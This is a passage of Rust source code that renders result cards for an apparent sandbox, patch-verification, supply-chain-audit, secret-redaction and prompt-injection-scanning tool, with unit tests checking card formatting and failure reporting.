use super::card::{
    blockquote, inline_code, last_line, render_progress_bar, tail_lines, text_field, Card,
    PROGRESS_WIDTH,
};
use super::sandbox;

pub(super) enum Summary {
    Sandbox {
        environment: String,
        instance_type: String,
    },
    Verify {
        environment: String,
        instance_type: String,
    },
    PrVerify {
        instance_type: String,
    },
    Supply,
    Redact,
    Injection,
}

pub(super) fn format_summary(
    summary: &Summary,
    value: &serde_json::Value,
    elapsed_ms: u64,
) -> String {
    match summary {
        Summary::Sandbox {
            environment,
            instance_type,
        } => sandbox_summary(environment, instance_type, value, elapsed_ms),
        Summary::Verify {
            environment,
            instance_type,
        } => verify_summary(environment, instance_type, value, elapsed_ms),
        Summary::PrVerify { instance_type } => pr_verify_summary(instance_type, value, elapsed_ms),
        Summary::Supply => supply_summary(value, elapsed_ms),
        Summary::Redact => redact_summary(value, elapsed_ms),
        Summary::Injection => injection_summary(value, elapsed_ms),
    }
}

fn execution_details(card: &mut Card, execution: &serde_json::Value, instance_type: &str) {
    // Non-AgentBox executions carry the actual backend's note, including on kept reuse.
    if let Some(note) = execution["sandbox_note"].as_str() {
        card.text(&format!("COMPUTE   {note}"));
    } else {
        card.fields(("COMPUTE", instance_type), ("BACKEND", "AgentBox"));
    }
}

fn upload_details(card: &mut Card, value: &serde_json::Value, label: &str) {
    let Some(digest) = value["snapshot_sha256"].as_str() else {
        return;
    };
    let source = text_field(value, "snapshot_source");
    card.text(&format!(
        "{label} {source} · {} files · {} non-UTF-8 · {} skipped · sha256:{digest:.12}",
        value["snapshot_file_count"], value["snapshot_binary_count"], value["skipped_binary_count"]
    ));
    if let Some(id) = value["snapshot_commit"].as_str() {
        card.text(&format!("COMMIT {id} · excludes uncommitted changes"));
    } else if let Some(id) = value["snapshot_tree"].as_str() {
        card.text(&format!("TREE {id} · excludes uncommitted changes"));
    }
}

fn sandbox_summary(
    environment: &str,
    instance_type: &str,
    value: &serde_json::Value,
    elapsed_ms: u64,
) -> String {
    let environment = value["image"].as_str().unwrap_or(environment);
    let exit_code = value["exit_code"].as_i64().unwrap_or(-1);
    let duration_ms = value["duration_ms"].as_u64().unwrap_or(elapsed_ms);
    let stdout = text_field(value, "stdout");
    let stderr = text_field(value, "stderr");
    // The provider can report a timed-out or cancelled run with exit code 0.
    let passed = value["passed"].as_bool().unwrap_or(false)
        && sandbox::output_passed(exit_code, stdout, stderr);
    let status = if passed { "✅ PASSED" } else { "❌ FAILED" };

    let mut card = Card::new("◈ AIRGAP SANDBOX EXECUTION");
    card.fields(("STATUS", status), ("EXIT CODE", &exit_code.to_string()));
    card.fields(
        ("IMAGE", environment),
        ("DURATION", &format!("{duration_ms}ms")),
    );
    execution_details(&mut card, value, instance_type);
    upload_details(&mut card, value, "UPLOAD");
    let kept = value["sandbox_id"].as_str();
    if let Some(id) = kept {
        card.fields(
            ("KEPT", id),
            (
                "IDLE CLOSE",
                &format!("{}s", value["keep_alive_secs"].as_u64().unwrap_or(0)),
            ),
        );
    }
    runs_lines(&mut card, value);
    if let Some(token) = value["replay_token"].as_str() {
        let shown: String = token.chars().take(24).collect();
        card.text(&format!(
            "REPLAY {shown}… (full token in replay_token; rerun with airgap replay <token>)"
        ));
    }
    card.divider();
    let stdout_truncated = value["stdout_truncated"].as_bool() == Some(true);
    let stderr_truncated = value["stderr_truncated"].as_bool() == Some(true);
    if passed {
        card.text("OUTPUT");
        card.output(stdout, Some(stdout_truncated));
        if stderr_truncated {
            card.text("(stderr truncated)");
        }
    } else {
        let (output, truncated, other_truncated) = if stderr.trim().is_empty() {
            (stdout, stdout_truncated, stderr_truncated)
        } else {
            (stderr, stderr_truncated, stdout_truncated)
        };
        card.text("DIAGNOSTIC TRACE");
        card.output(output, Some(truncated));
        if other_truncated {
            card.text(if stderr.trim().is_empty() {
                "(stderr truncated)"
            } else {
                "(stdout truncated)"
            });
        }
        card.divider();
        card.text("💡 REMEDY");
        card.text(&sandbox_remedy(
            exit_code,
            output,
            &format!("{stdout}\n{stderr}"),
            stdout_truncated || stderr_truncated,
        ));
        failure_line(&mut card, value);
    }
    card.cleanup_warning(value);
    let compacted = value["output_compacted"] == true;
    if kept.is_some() || compacted {
        card.divider();
    }
    if let Some(id) = kept {
        card.text(&format!("♻️  Kept open as sandbox_id {id}: files and installed packages carry over. Reuse it with airgap_sandbox_run sandbox_id=\"{id}\", inspect artifacts with airgap_sandbox_read, and close it with airgap_sandbox_close when done."));
    }
    if compacted {
        card.text("✂️  Output was shortened to max_output_chars (head, tail, errors and test summaries kept).");
    }
    card.finish()
}

const OOM_REMEDY: &str = "Process was terminated by SIGKILL (Out of Memory). Try allocating more memory with GMI_AGENTBOX_INSTANCE_TYPE=gmi.sandbox.large or running fewer parallel workers.";

/// `output` is the stream shown to the agent; `all_output` is stdout and stderr combined.
fn sandbox_remedy(exit_code: i64, output: &str, all_output: &str, truncated: bool) -> String {
    if exit_code == 0 && truncated {
        return "Command exited 0, but stdout or stderr exceeded the capture limit and was truncated. Reduce output volume or write logs to a file.".into();
    }
    let lower = output.to_ascii_lowercase();
    let failed_tests = sandbox::test_counts(all_output)
        .1
        .filter(|failed| *failed > 0);
    match exit_code {
        127 => "Executable not found in container image. Install it in the command or pass an `image` that provides it.".into(),
        126 => "Command found but not executable. Check file permissions or invoke it through its interpreter.".into(),
        137 => OOM_REMEDY.into(),
        _ if sandbox::killed(all_output) => OOM_REMEDY.into(),
        124 => "Process exceeded its time limit. Raise `timeout_secs` or reduce the workload.".into(),
        _ if lower.contains("cannot find module")
            || lower.contains("no module named")
            || lower.contains("unresolved import") =>
        {
            "A dependency is missing from the sandbox. Install it in the command or upload the manifest and sources it needs.".into()
        }
        _ if failed_tests.is_some() => format!(
            "{} test(s) failed. Fix the failing tests and re-run.",
            failed_tests.unwrap_or_default()
        ),
        _ => match last_line(output) {
            Some(line) => format!("Fix the reported error and re-run: {}", inline_code(line)),
            None => "The command failed without output. Re-run with verbose flags to see the cause.".into(),
        },
    }
}

fn verify_summary(
    environment: &str,
    instance_type: &str,
    value: &serde_json::Value,
    elapsed_ms: u64,
) -> String {
    let verified = value["verified"].as_bool().unwrap_or(false);
    let execution = &value["execution"];
    let duration_ms = execution["duration_ms"].as_u64().unwrap_or(elapsed_ms);
    let passed = value["tests_passed"].as_u64();
    let failed = value["tests_failed"].as_u64();
    let verdict = if verified {
        "✅ VERIFIED"
    } else {
        "❌ UNVERIFIED"
    };
    let counts = passed.zip(failed);
    let status = match counts {
        Some((passed, failed)) => format!("{passed} passed · {failed} failed"),
        None => "no recognized test summary".into(),
    };

    let mut card = Card::new("◈ AIRGAP PATCH VERIFICATION");
    card.fields(
        ("VERDICT", verdict),
        ("DURATION", &format!("{duration_ms}ms")),
    );
    card.text(&format!("STATUS    {status}"));
    card.text(&format!("IMAGE     {environment}"));
    execution_details(&mut card, execution, instance_type);
    upload_details(&mut card, value, "BASE");
    runs_lines(&mut card, value);
    proof_lines(&mut card, value);
    card.divider();
    card.text("TEST SUITE METRICS");
    card.text(&match counts {
        Some((passed, failed)) => {
            let total = passed.saturating_add(failed);
            let percent = if total == 0 {
                0
            } else {
                (u128::from(passed) * 100 + u128::from(total) / 2) / u128::from(total)
            };
            format!(
                "Pass Rate: {percent}% [{}] {passed}/{total}",
                render_progress_bar(passed, total, PROGRESS_WIDTH)
            )
        }
        None => format!(
            "Pass Rate: n/a [{}] no recognized test summary",
            render_progress_bar(0, 0, PROGRESS_WIDTH)
        ),
    });
    card.divider();
    if verified {
        card.text("✅ Patch applied cleanly to the base snapshot and the test suite passed.");
    } else {
        let mut reasons = Vec::new();
        if value["command_passed"].as_bool() == Some(false) {
            let exit_code = execution["exit_code"].as_i64().unwrap_or(-1);
            reasons.push(format!(
                "Patch apply or test command failed (exit code {exit_code})."
            ));
        }
        if execution["stdout_truncated"].as_bool() == Some(true)
            || execution["stderr_truncated"].as_bool() == Some(true)
        {
            reasons.push("Output was truncated, so the test summary cannot be trusted.".into());
        }
        if value["flaky"].as_bool() == Some(true) {
            reasons.push("Repeated runs disagreed (flaky).".into());
        }
        match counts {
            Some((passed, failed)) => {
                if passed == 0 {
                    reasons.push("No passing tests were observed.".into());
                }
                if failed > 0 {
                    reasons.push(format!("{failed} test(s) failed."));
                }
            }
            None => reasons.push("No recognized Rust or pytest test summary in the output.".into()),
        }
        card.text("FAILURE REASONS");
        for reason in &reasons {
            card.bullet(reason);
        }
        failure_line(&mut card, value);
        let stderr = text_field(execution, "stderr");
        let output = if stderr.trim().is_empty() {
            text_field(execution, "stdout")
        } else {
            stderr
        };
        let tail = tail_lines(output, 20);
        if !tail.is_empty() {
            card.divider();
            card.text("OUTPUT (last 20 lines)");
            card.output(&tail, None);
        }
    }
    card.cleanup_warning(execution);
    card.divider();
    if let Some(fallback) = value["fallback"].as_str() {
        card.text(&format!(
            "FALLBACK: ran via {fallback} fallback after a provider execution error."
        ));
    }
    if let Some(receipt) = receipt_line(&value["evidence_receipt"]) {
        card.text(&receipt);
    }
    card.finish()
}

fn pr_verify_summary(instance_type: &str, value: &serde_json::Value, elapsed_ms: u64) -> String {
    let status_str = value["status"].as_str().unwrap_or("failed");
    let verdict = match status_str {
        "verified" => "✅ VERIFIED",
        "blocked" => "🚨 BLOCKED",
        "unconfirmed" => "⚠️ NOT CONFIRMED",
        _ => "❌ FAILED",
    };
    let duration_ms = value["duration_ms"].as_u64().unwrap_or(elapsed_ms);
    let pr_label = format!(
        "{}/{}#{}",
        value["pr"]["owner"].as_str().unwrap_or("?"),
        value["pr"]["repo"].as_str().unwrap_or("?"),
        value["pr"]["number"].as_u64().unwrap_or(0)
    );
    let short_sha = value["head_sha"]
        .as_str()
        .map(|s| &s[..s.len().min(7)])
        .unwrap_or("unknown");
    let image = value["image"].as_str().unwrap_or("auto");

    let inj_label = match value["injection_scan"]["threat_level"].as_str() {
        Some("clean") if value["injection_scan"]["is_safe"].as_bool() == Some(true) => "✅ SAFE",
        Some("malicious") => "🚨 MALICIOUS",
        _ => "⚠️ SUSPICIOUS",
    };
    let supply_count = value["supply_audit"]["flagged_scripts"]
        .as_array()
        .map(Vec::len)
        .unwrap_or(0);
    let supply_label = if supply_count == 0 {
        "✅ CLEAN (0)".to_owned()
    } else {
        format!("🚨 HIGH ({supply_count})")
    };

    let mut card = Card::new("◈ AIRGAP 1-SHOT PR VERIFICATION");
    card.fields(
        ("VERDICT", verdict),
        ("DURATION", &format!("{duration_ms}ms")),
    );
    card.text(&format!("PR        {pr_label} @ {short_sha}"));
    if let Some(execution) = value.get("execution").filter(|v| v.is_object()) {
        card.text(&format!("IMAGE     {image}"));
        execution_details(&mut card, execution, instance_type);
    }
    card.divider();
    card.text("SECURITY GATES");
    card.fields(("INJECTION", inj_label), ("SUPPLY", &supply_label));

    if status_str == "blocked" {
        card.divider();
        card.text("BLOCKED BEFORE SANDBOX PROVISIONING");
        if let Some(reason) = value["blocked_reason"].as_str() {
            card.bullet(reason);
        }
        if let Some(flags) = value["supply_audit"]["flagged_scripts"].as_array() {
            for flag in flags.iter().filter_map(serde_json::Value::as_str) {
                card.bullet(flag);
            }
        }
    } else {
        let passed = value["tests_passed"].as_u64();
        let failed = value["tests_failed"].as_u64();
        card.divider();
        card.text("TEST SUITE METRICS");
        card.text(&match passed.zip(failed) {
            Some((p, f)) => {
                let total = p.saturating_add(f);
                let pct = if total == 0 {
                    0
                } else {
                    (u128::from(p) * 100 + u128::from(total) / 2) / u128::from(total)
                };
                format!(
                    "Pass Rate: {pct}% [{}] {p}/{total}",
                    render_progress_bar(p, total, PROGRESS_WIDTH)
                )
            }
            None => format!(
                "Command: {}",
                if value["command_passed"].as_bool() == Some(true) {
                    "exited 0 (no recognized test summary)"
                } else {
                    "failed (no recognized test summary)"
                }
            ),
        });

        let execution = &value["execution"];
        if status_str != "verified" {
            let stdout = text_field(execution, "stdout");
            let stderr = text_field(execution, "stderr");
            let combined = match (stdout.trim().is_empty(), stderr.trim().is_empty()) {
                (false, false) => format!("{stdout}\n{stderr}"),
                (false, true) => stdout.to_owned(),
                (true, false) => stderr.to_owned(),
                (true, true) => String::new(),
            };
            let tail = tail_lines(&combined, 20);
            if !tail.is_empty() {
                card.divider();
                card.text("DIAGNOSTIC TRACE (last 20 lines)");
                card.output(&tail, None);
            }
            failure_line(&mut card, value);
            if let Some(reason) = value["failure_reason"].as_str() {
                card.bullet(reason);
            }
            let base = &value["base_comparison"];
            if let (Some(sha), Some(base_status)) =
                (base["base_sha"].as_str(), base["status"].as_str())
            {
                card.text(&format!(
                    "BASE      {} {base_status} with the same command",
                    &sha[..sha.len().min(7)]
                ));
            }
        }
        card.cleanup_warning(execution);
    }

    card.divider();
    if let Some(receipt) = receipt_line(&value["evidence_receipt"]) {
        card.text(&receipt);
    }
    card.text("Checked by airgap · https://www.useairgap.dev");
    card.finish()
}

fn runs_lines(card: &mut Card, value: &serde_json::Value) {
    let Some(runs) = value["runs"].as_array().filter(|runs| !runs.is_empty()) else {
        return;
    };
    let marks = runs
        .iter()
        .map(|run| {
            let mark = if run["passed"].as_bool() == Some(true) {
                "✅"
            } else {
                "❌"
            };
            format!("{} {mark}", run["label"].as_str().unwrap_or("?"))
        })
        .collect::<Vec<_>>()
        .join(" · ");
    let state = match value["flaky"].as_bool() {
        Some(true) => "FLAKY: ",
        Some(false) => "STABLE: ",
        None => "",
    };
    card.text(&format!("RUNS {state}{marks}"));
    if let Some(seed) = value["seed"].as_u64() {
        card.text(&format!(
            "SEED {seed} (exported as AIRGAP_SEED and PYTHONHASHSEED)"
        ));
    }
    if value["incomplete"].as_bool() == Some(true) {
        card.text("⚠️  The output ended before every run reported, so the result is not trusted.");
    }
}

fn proof_lines(card: &mut Card, value: &serde_json::Value) {
    let Some(verdict) = value["verdict"].as_str() else {
        return;
    };
    let meaning = match verdict {
        "PROVEN_FIX" => "the tests failed before the code changes and passed after them",
        "VACUOUS_PASS" => "the tests already passed before the code changes, so they prove nothing",
        "STILL_FAILING" => "the tests failed before and after the code changes",
        "REGRESSION" => "the tests passed before the code changes and failed after them",
        "PATCH_NOT_APPLIED" => "the patch did not apply",
        _ => "the runs were cut off, flaky or had no recognized test summary",
    };
    card.text(&format!("FIX PROOF {verdict}: {meaning}"));
    if value["before_with_patch_tests"].as_bool() == Some(false) {
        card.text(
            "The before run used the base tests only: no test files could be split from the patch.",
        );
    }
}

fn failure_line(card: &mut Card, value: &serde_json::Value) {
    if let Some(id) = value["failure_id"].as_str() {
        card.text(&format!(
            "FAILURE ID {id} (the same id on a retry means the same failure)"
        ));
    }
}

fn receipt_line(receipt: &serde_json::Value) -> Option<String> {
    let sha = receipt["receipt_sha256"].as_str()?;
    let short = &sha[..sha.len().min(16)];
    let status = if receipt["signature"].as_str().is_some() {
        "signed"
    } else {
        "unsigned"
    };
    Some(format!("RECEIPT: sha256:{short}... ({status})"))
}

fn supply_summary(value: &serde_json::Value, elapsed_ms: u64) -> String {
    let flagged: Vec<&str> = value["flagged_scripts"]
        .as_array()
        .map(|items| items.iter().filter_map(serde_json::Value::as_str).collect())
        .unwrap_or_default();
    let count = flagged.len();
    let advisory_count = value["advisories"].as_array().map_or(0, Vec::len);
    let osv_scanned = value["osv_scanned"].as_bool().unwrap_or(false);
    // Flags that run code at install or build time outrank flags that only point at
    // an alternate dependency source.
    let executes_code = flagged.iter().any(|flag| {
        flag.starts_with("npm script ")
            || flag.contains("build script")
            || flag.contains("execute at build time")
    });
    let risk = if value["risk_score"].as_str() == Some("low") || count == 0 {
        "✅ CLEAN"
    } else if executes_code || advisory_count > 0 {
        "🚨 HIGH"
    } else {
        "⚠️ MEDIUM"
    };
    let noun = if count == 1 { "item" } else { "items" };
    let scope = if osv_scanned {
        "Manifest + OSV"
    } else {
        "Manifest heuristics"
    };

    let mut card = Card::new("◈ AIRGAP SUPPLY-CHAIN AUDIT");
    card.fields(("RISK", risk), ("DURATION", &format!("{elapsed_ms}ms")));
    card.fields(("FLAGGED", &format!("{count} {noun}")), ("SCOPE", scope));
    card.divider();
    if flagged.is_empty() {
        card.text(if osv_scanned {
            "No install-time scripts, alternate dependency sources or OSV advisories found."
        } else {
            "No install-time scripts or alternate dependency sources found. Manifest heuristics only; not an advisory scan."
        });
    } else {
        card.text("FLAGGED COMMANDS");
        for flag in flagged {
            card.bullet(flag);
        }
    }
    card.divider();
    card.text(if osv_scanned {
        "🔒 Manifest and OSV checks evaluated. Local host protected."
    } else {
        "🔒 Manifest heuristics evaluated. Local host protected."
    });
    card.finish()
}

fn redact_summary(value: &serde_json::Value, elapsed_ms: u64) -> String {
    let count = value["redacted_items_count"].as_u64().unwrap_or(0);
    let noun = if count == 1 { "Secret" } else { "Secrets" };
    format!(
        "◈ **Airgap Secret Redactor** · ⏱️ **{elapsed_ms}ms**\n\
         🔒 **{count} {noun} Redacted**\n\n{}",
        blockquote(text_field(value, "sanitized_text"))
    )
}

fn injection_summary(value: &serde_json::Value, elapsed_ms: u64) -> String {
    // The classifier returns a threat level, not a score; the score is a fixed display
    // mapping of that level so agents can compare results at a glance.
    let (icon, verdict, score) = match value["threat_level"].as_str() {
        Some("clean") if value["is_safe"].as_bool() == Some(true) => ("✅", "SAFE", "0/100"),
        Some("malicious") => ("🚨", "MALICIOUS", "100/100"),
        Some("unknown") => ("❔", "UNKNOWN", "n/a"),
        _ => ("⚠️", "SUSPICIOUS", "50/100"),
    };
    let model_scanned = value["model_scanned"].as_bool() != Some(false);
    let findings: Vec<&str> = value["findings"]
        .as_array()
        .map(|items| items.iter().filter_map(serde_json::Value::as_str).collect())
        .unwrap_or_default();
    let heuristics: Vec<&str> = value["heuristic_findings"]
        .as_array()
        .map(|items| items.iter().filter_map(serde_json::Value::as_str).collect())
        .unwrap_or_default();
    let mut lines: Vec<String> = findings
        .iter()
        .chain(heuristics.iter().filter(|h| !findings.contains(h)))
        .map(|finding| format!("- {finding}"))
        .collect();
    if lines.is_empty() {
        lines.push(if model_scanned {
            "No indirect prompt injection or jailbreak patterns detected.".into()
        } else {
            "No local heuristic matched. That does not mean the text is safe.".into()
        });
    }
    if !model_scanned {
        lines.push(
            "Model scan skipped: GMI_MAAS_API_KEY is not set, so only local heuristics ran.".into(),
        );
    }
    format!(
        "◈ **Airgap Prompt Defense** · ⏱️ **{elapsed_ms}ms**\n\
         {icon} **Verdict: {verdict}** (Risk Score: {score})\n\n{}",
        blockquote(&lines.join("\n"))
    )
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::super::card::{display_width, fit, wrap, CARD_TEXT, CARD_WIDTH};
    use super::*;

    const LEGACY: [&str; 3] = ["▄▀█", "┌", "└"];

    fn assert_clean(out: &str) {
        for legacy in LEGACY {
            assert!(!out.contains(legacy), "legacy art {legacy:?} in:\n{out}");
        }
    }

    /// Every row of a card must have the same display width and box-drawing frame.
    fn assert_card(out: &str) {
        assert_clean(out);
        let lines: Vec<&str> = out.lines().collect();
        assert!(lines.len() >= 3, "{out}");
        assert!(
            lines[0].starts_with("╭─ ") && lines[0].ends_with('╮'),
            "{out}"
        );
        assert!(lines[lines.len() - 1].starts_with('╰'), "{out}");
        for line in &lines[1..lines.len() - 1] {
            assert!(
                (line.starts_with('│') && line.ends_with('│'))
                    || (line.starts_with('├') && line.ends_with('┤')),
                "bad frame {line:?} in:\n{out}"
            );
        }
        for line in &lines {
            assert_eq!(
                display_width(line),
                CARD_WIDTH + 2,
                "misaligned {line:?} in:\n{out}"
            );
        }
    }

    /// Card text without frames or wrapping, for phrase assertions.
    fn flat(out: &str) -> String {
        out.lines()
            .map(|line| line.trim_matches(|c: char| "│├┤╭╮╰╯─ ".contains(c)))
            .flat_map(str::split_whitespace)
            .collect::<Vec<_>>()
            .join(" ")
    }

    fn sandbox(value: &serde_json::Value) -> String {
        format_summary(
            &Summary::Sandbox {
                environment: "docker.io/library/python:3.12-bookworm".into(),
                instance_type: "gmi.sandbox.medium".into(),
            },
            value,
            9,
        )
    }

    fn verify(value: &serde_json::Value) -> String {
        format_summary(
            &Summary::Verify {
                environment: "docker.io/library/rust:1-bookworm".into(),
                instance_type: "gmi.sandbox.medium".into(),
            },
            value,
            5,
        )
    }

    #[test]
    fn cards_explain_the_upload_not_the_entire_workspace() {
        let upload = json!({"snapshot_source":"git_ref", "snapshot_file_count":2,
            "snapshot_binary_count":1, "skipped_binary_count":0,
            "snapshot_commit":"abcdef1234567890", "snapshot_sha256":"0123456789abcdef"});
        let text = flat(&sandbox(&upload));
        for part in [
            "git_ref",
            "abcdef123456",
            "0123456789ab",
            "uncommitted",
            "1 non-UTF-8",
        ] {
            assert!(text.contains(part), "{text}");
        }
        assert!(flat(&verify(&upload)).contains("0123456789ab"));
    }

    #[test]
    fn sandbox_pass_card_shows_status_compute_and_output() {
        let value = json!({"exit_code":0,"stdout":"hello\n","stderr":"","duration_ms":42,"passed":true,"stdout_truncated":false,"stderr_truncated":false});
        let out = sandbox(&value);
        assert_card(&out);
        assert!(out.starts_with("╭─ ◈ AIRGAP SANDBOX EXECUTION ─"), "{out}");
        let lines: Vec<&str> = out.lines().collect();
        assert!(lines[1].starts_with("│  STATUS    ✅ PASSED"), "{out}");
        assert!(lines[1].contains("EXIT CODE  0 "), "{out}");
        assert!(lines[2].contains("IMAGE     docker.io/library/python:3.12-bookworm"));
        assert!(lines[2].contains("DURATION   42ms"));
        assert!(lines[3].contains("COMPUTE   gmi.sandbox.medium"));
        assert!(lines[3].contains("AgentBox"));
        assert!(out.contains("│  OUTPUT "), "{out}");
        assert!(out.contains("│  hello "), "{out}");
        assert!(!out.contains("REMEDY"));
        assert!(!out.contains("100% Host Guarded"));
    }

    #[test]
    fn cards_report_the_execution_boundary_instead_of_the_server_default() {
        let execution = json!({"exit_code":0,"stdout":"ok","passed":true,
            "sandbox_note":"ran in a local Docker container, which shares the host kernel"});
        let verified = json!({"status":"verified","verified":true,"execution":execution});
        for out in [
            sandbox(&execution),
            verify(&verified),
            pr_verify_summary("gmi.sandbox.medium", &verified, 1),
        ] {
            assert_card(&out);
            let text = flat(&out);
            assert!(text.contains("shares the host kernel"), "{text}");
            for claim in ["gmi.sandbox", "Host Guarded", "cloud sandbox", "microVM"] {
                assert!(!text.contains(claim), "{text}");
            }
        }
    }

    #[test]
    fn sandbox_failure_shows_trace_and_remedy() {
        let value = json!({"exit_code":127,"stdout":"","stderr":"sh: 1: foo: not found\n","duration_ms":7,"passed":false,"stdout_truncated":false,"stderr_truncated":true});
        let out = sandbox(&value);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("STATUS ❌ FAILED"), "{text}");
        assert!(text.contains("EXIT CODE 127"), "{text}");
        assert!(
            text.contains("DIAGNOSTIC TRACE sh: 1: foo: not found (output truncated)"),
            "{text}"
        );
        assert!(
            text.contains("💡 REMEDY Executable not found in container image"),
            "{text}"
        );
    }

    #[test]
    fn sandbox_exit_zero_without_passed_is_failed() {
        let value = json!({"exit_code":0,"stdout":"","stderr":"","duration_ms":7,"passed":false,"stdout_truncated":false,"stderr_truncated":false,"cleanup_warning":"remote cleanup failed"});
        let out = sandbox(&value);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("❌ FAILED"), "{text}");
        assert!(text.contains("(no output)"), "{text}");
        assert!(text.contains("⚠️ CLEANUP remote cleanup failed"), "{text}");
        assert!(text.contains("failed without output"), "{text}");
    }

    #[test]
    fn sandbox_oom_kill_is_failed_with_memory_remedy() {
        for value in [
            json!({"exit_code":137,"stdout":"","stderr":"","duration_ms":7,"passed":false}),
            json!({"exit_code":0,"stdout":"","stderr":"sh: line 1:    42 Killed    node vitest\n","duration_ms":7,"passed":true}),
        ] {
            let out = sandbox(&value);
            assert_card(&out);
            let text = flat(&out);
            assert!(text.contains("❌ FAILED"), "{text}");
            assert!(
                text.contains("terminated by SIGKILL (Out of Memory)"),
                "{text}"
            );
            assert!(
                text.contains("GMI_AGENTBOX_INSTANCE_TYPE=gmi.sandbox.large"),
                "{text}"
            );
        }
    }

    #[test]
    fn sandbox_exit_zero_with_failed_tests_is_failed() {
        let value = json!({"exit_code":0,"stdout":"test result: FAILED. 2 passed; 1 failed;\n","stderr":"","duration_ms":7,"passed":true});
        let text = flat(&sandbox(&value));
        assert!(text.contains("❌ FAILED EXIT CODE 0"), "{text}");
        assert!(text.contains("1 test(s) failed."), "{text}");
    }

    #[test]
    fn sandbox_remedies_cover_each_failure_class() {
        for (code, stderr, expected) in [
            (126, "denied", "not executable"),
            (124, "", "time limit"),
            (1, "Error: Cannot find module 'x'", "dependency is missing"),
            (1, "boom\n\n", "Fix the reported error and re-run: `boom`"),
        ] {
            let value = json!({"exit_code":code,"stdout":"","stderr":stderr,"passed":false});
            let text = flat(&sandbox(&value));
            assert!(text.contains(expected), "{text}");
        }
    }

    #[test]
    fn untrusted_output_is_cleaned_wrapped_and_aligned() {
        let stdout = format!(
            "\x1b[32mok\x1b[0m\tdone\nprogress 10%\rprogress 100%\n\x1b]0;title\x07bell\x07\n  indented line\n{}\n{}",
            "x".repeat(200),
            "word ".repeat(40)
        );
        let value =
            json!({"exit_code":0,"stdout":stdout,"stderr":"","duration_ms":1,"passed":true});
        let out = sandbox(&value);
        assert_card(&out);
        assert!(!out.contains('\x1b') && !out.contains('\x07') && !out.contains('\r'));
        assert!(out.contains("│  ok    done "), "{out}");
        assert!(out.contains("│  progress 100% "), "{out}");
        assert!(!out.contains("progress 10%"), "{out}");
        assert!(out.contains("│  bell "), "{out}");
        assert!(out.contains("│    indented line "), "{out}");
        assert!(out.contains(&format!("│  {}  │", "x".repeat(CARD_TEXT))));
    }

    #[test]
    fn long_field_values_are_truncated_with_ellipsis() {
        let out = format_summary(
            &Summary::Sandbox {
                environment: format!("registry.example/{}", "very-long-image-name/".repeat(5)),
                instance_type: "gmi.sandbox.extra-extra-extra-large".into(),
            },
            &json!({"exit_code":0,"stdout":"ok","passed":true}),
            3,
        );
        assert_card(&out);
        assert!(out.contains('…'), "{out}");
        assert!(out.contains("DURATION   3ms"), "{out}");
    }

    #[test]
    fn verify_card_reports_pass_rate_and_compute() {
        let ok = json!({"verified":true,"command_passed":true,"tests_passed":3,"tests_failed":0,"execution":{"exit_code":0,"stdout":"","stderr":"","duration_ms":120,"stdout_truncated":false,"stderr_truncated":false}});
        let out = verify(&ok);
        assert_card(&out);
        assert!(out.starts_with("╭─ ◈ AIRGAP PATCH VERIFICATION ─"), "{out}");
        let lines: Vec<&str> = out.lines().collect();
        assert!(lines[1].starts_with("│  VERDICT   ✅ VERIFIED"), "{out}");
        assert!(lines[1].contains("DURATION   120ms"), "{out}");
        assert!(
            lines[2].starts_with("│  STATUS    3 passed · 0 failed"),
            "{out}"
        );
        assert!(lines[4].contains("COMPUTE   gmi.sandbox.medium"), "{out}");
        assert!(lines[3].starts_with("│  IMAGE     docker.io/library/rust:1-bookworm"));
        assert!(lines[4].contains("AgentBox"), "{out}");
        assert!(out.contains(&format!(
            "│  Pass Rate: 100% [{}] 3/3 ",
            "█".repeat(PROGRESS_WIDTH)
        )));
        let text = flat(&out);
        assert!(text.contains("TEST SUITE METRICS"));
        assert!(text.contains("✅ Patch applied cleanly"));
        assert!(!text.contains("FALLBACK:"));
        assert!(!text.contains("Zero Host Contamination"));
    }

    #[test]
    fn verify_card_notes_sandbox_run_fallback() {
        let ok = json!({
            "verified": true,
            "command_passed": true,
            "tests_passed": 3,
            "tests_failed": 0,
            "fallback": "sandbox_run",
            "execution": {
                "exit_code": 0,
                "stdout": "",
                "stderr": "",
                "duration_ms": 120,
                "stdout_truncated": false,
                "stderr_truncated": false
            }
        });
        let out = verify(&ok);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("VERDICT ✅ VERIFIED"), "{text}");
        assert!(
            text.contains(
                "FALLBACK: ran via sandbox_run fallback after a provider execution error"
            ),
            "{text}"
        );
        assert!(!text.contains("Zero Host Contamination"));
    }

    #[test]
    fn verify_card_lists_failure_reasons_and_output_tail() {
        let bad = json!({"verified":false,"command_passed":false,"tests_passed":null,"tests_failed":null,"execution":{"exit_code":1,"stdout":"","stderr":"error: patch failed","duration_ms":80,"stdout_truncated":true,"stderr_truncated":false,"cleanup_warning":"remote cleanup failed"}});
        let out = verify(&bad);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("VERDICT ❌ UNVERIFIED"), "{text}");
        assert!(text.contains("STATUS no recognized test summary"), "{text}");
        assert!(out.contains(&format!(
            "Pass Rate: n/a [{}] no recognized test summary",
            "░".repeat(PROGRESS_WIDTH)
        )));
        assert!(text.contains("FAILURE REASONS • Patch apply or test command failed (exit code 1). • Output was truncated, so the test summary cannot be trusted. • No recognized Rust or pytest test summary in the output."), "{text}");
        assert!(
            text.contains("OUTPUT (last 20 lines) error: patch failed"),
            "{text}"
        );
        assert!(text.contains("⚠️ CLEANUP remote cleanup failed"), "{text}");
    }

    #[test]
    fn repeated_runs_show_flakiness_and_seed() {
        let value = json!({"exit_code":0,"stdout":"","stderr":"","duration_ms":7,"passed":false,"stdout_truncated":false,"stderr_truncated":false,"flaky":true,"seed":7,"runs":[{"label":"run1","passed":true},{"label":"run2","passed":false}]});
        let out = sandbox(&value);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("RUNS FLAKY: run1 ✅ · run2 ❌"), "{text}");
        assert!(
            text.contains("SEED 7 (exported as AIRGAP_SEED and PYTHONHASHSEED)"),
            "{text}"
        );
        let bad = json!({"verified":false,"command_passed":false,"tests_passed":2,"tests_failed":1,"flaky":true,"incomplete":true,"runs":[{"label":"run1","passed":true},{"label":"run2","passed":false}],"execution":{"exit_code":1,"stdout":"","stderr":"x","duration_ms":5,"stdout_truncated":false,"stderr_truncated":false}});
        let out = verify(&bad);
        assert_card(&out);
        let text = flat(&out);
        assert!(
